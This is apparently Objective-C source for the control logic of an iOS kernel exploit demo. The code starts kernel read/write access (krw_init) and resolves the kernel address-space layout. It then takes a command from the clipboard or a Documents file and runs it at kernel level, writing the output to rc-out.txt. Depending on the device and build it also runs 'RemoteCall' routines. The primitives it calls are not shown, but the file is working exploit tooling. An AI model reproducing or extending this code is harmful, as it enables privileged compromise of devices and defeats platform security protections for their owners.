static NSString *RCDemoCommandText(NSString **sourceOut)
{
    if (gRCDemoCommand.length) {
        NSString *cmd = [gRCDemoCommand stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        gRCDemoCommand = nil;
        if ([cmd hasPrefix:@"rc:"]) cmd = [cmd substringFromIndex:3];
        cmd = [cmd stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (sourceOut) *sourceOut = @"pasteboard";
        return cmd;
    }
    NSString *path = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/rc-cmd.txt"];
    if (![NSFileManager.defaultManager fileExistsAtPath:path]) return nil;
    NSString *text = [NSString stringWithContentsOfFile:path
        encoding:NSUTF8StringEncoding error:NULL];
    [[NSFileManager defaultManager] removeItemAtPath:path error:NULL];
    if (!text.length) return nil;
    if ([text hasPrefix:@"rc:"]) text = [text substringFromIndex:3];
    if (sourceOut) *sourceOut = @"file";
    return text;
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = attached && krw_duo_remote_call(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    }, ^(NSString *line) {
        DemoLog(line);
    }, &error);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            report(DemoPhaseFailed);
            return;
        }

        if (target == RCDemoTargetLegacy24B156) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        NSString *commandSource = nil;
        NSString *command = RCDemoCommandText(&commandSource);
        if (command.length) {
            NSString *trimmed = [command stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceAndNewlineCharacterSet];
            if ([trimmed caseInsensitiveCompare:@"remotecall"] != NSOrderedSame) {
                NSString *result = RCDemoRunKernelCommands(trimmed, info);
                NSString *outPath = [NSHomeDirectory()
                    stringByAppendingPathComponent:@"Documents/rc-out.txt"];
                [result writeToFile:outPath atomically:YES
                           encoding:NSUTF8StringEncoding error:NULL];
                DemoLog([NSString stringWithFormat:
                    @"RC CMD done source=%@ out=rc-out.txt bytes=%lu",
                    commandSource, (unsigned long)result.length]);
                report(DemoPhaseDone);
                return;
            }
            DemoLog(@"RC CMD remotecall demo requested");
        } else {
            DemoLog(@"RC CMD missing: no clipboard command and no Documents/rc-cmd.txt -> skip RemoteCall (no overlay)");
            report(DemoPhaseFailed);
            return;
        }

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
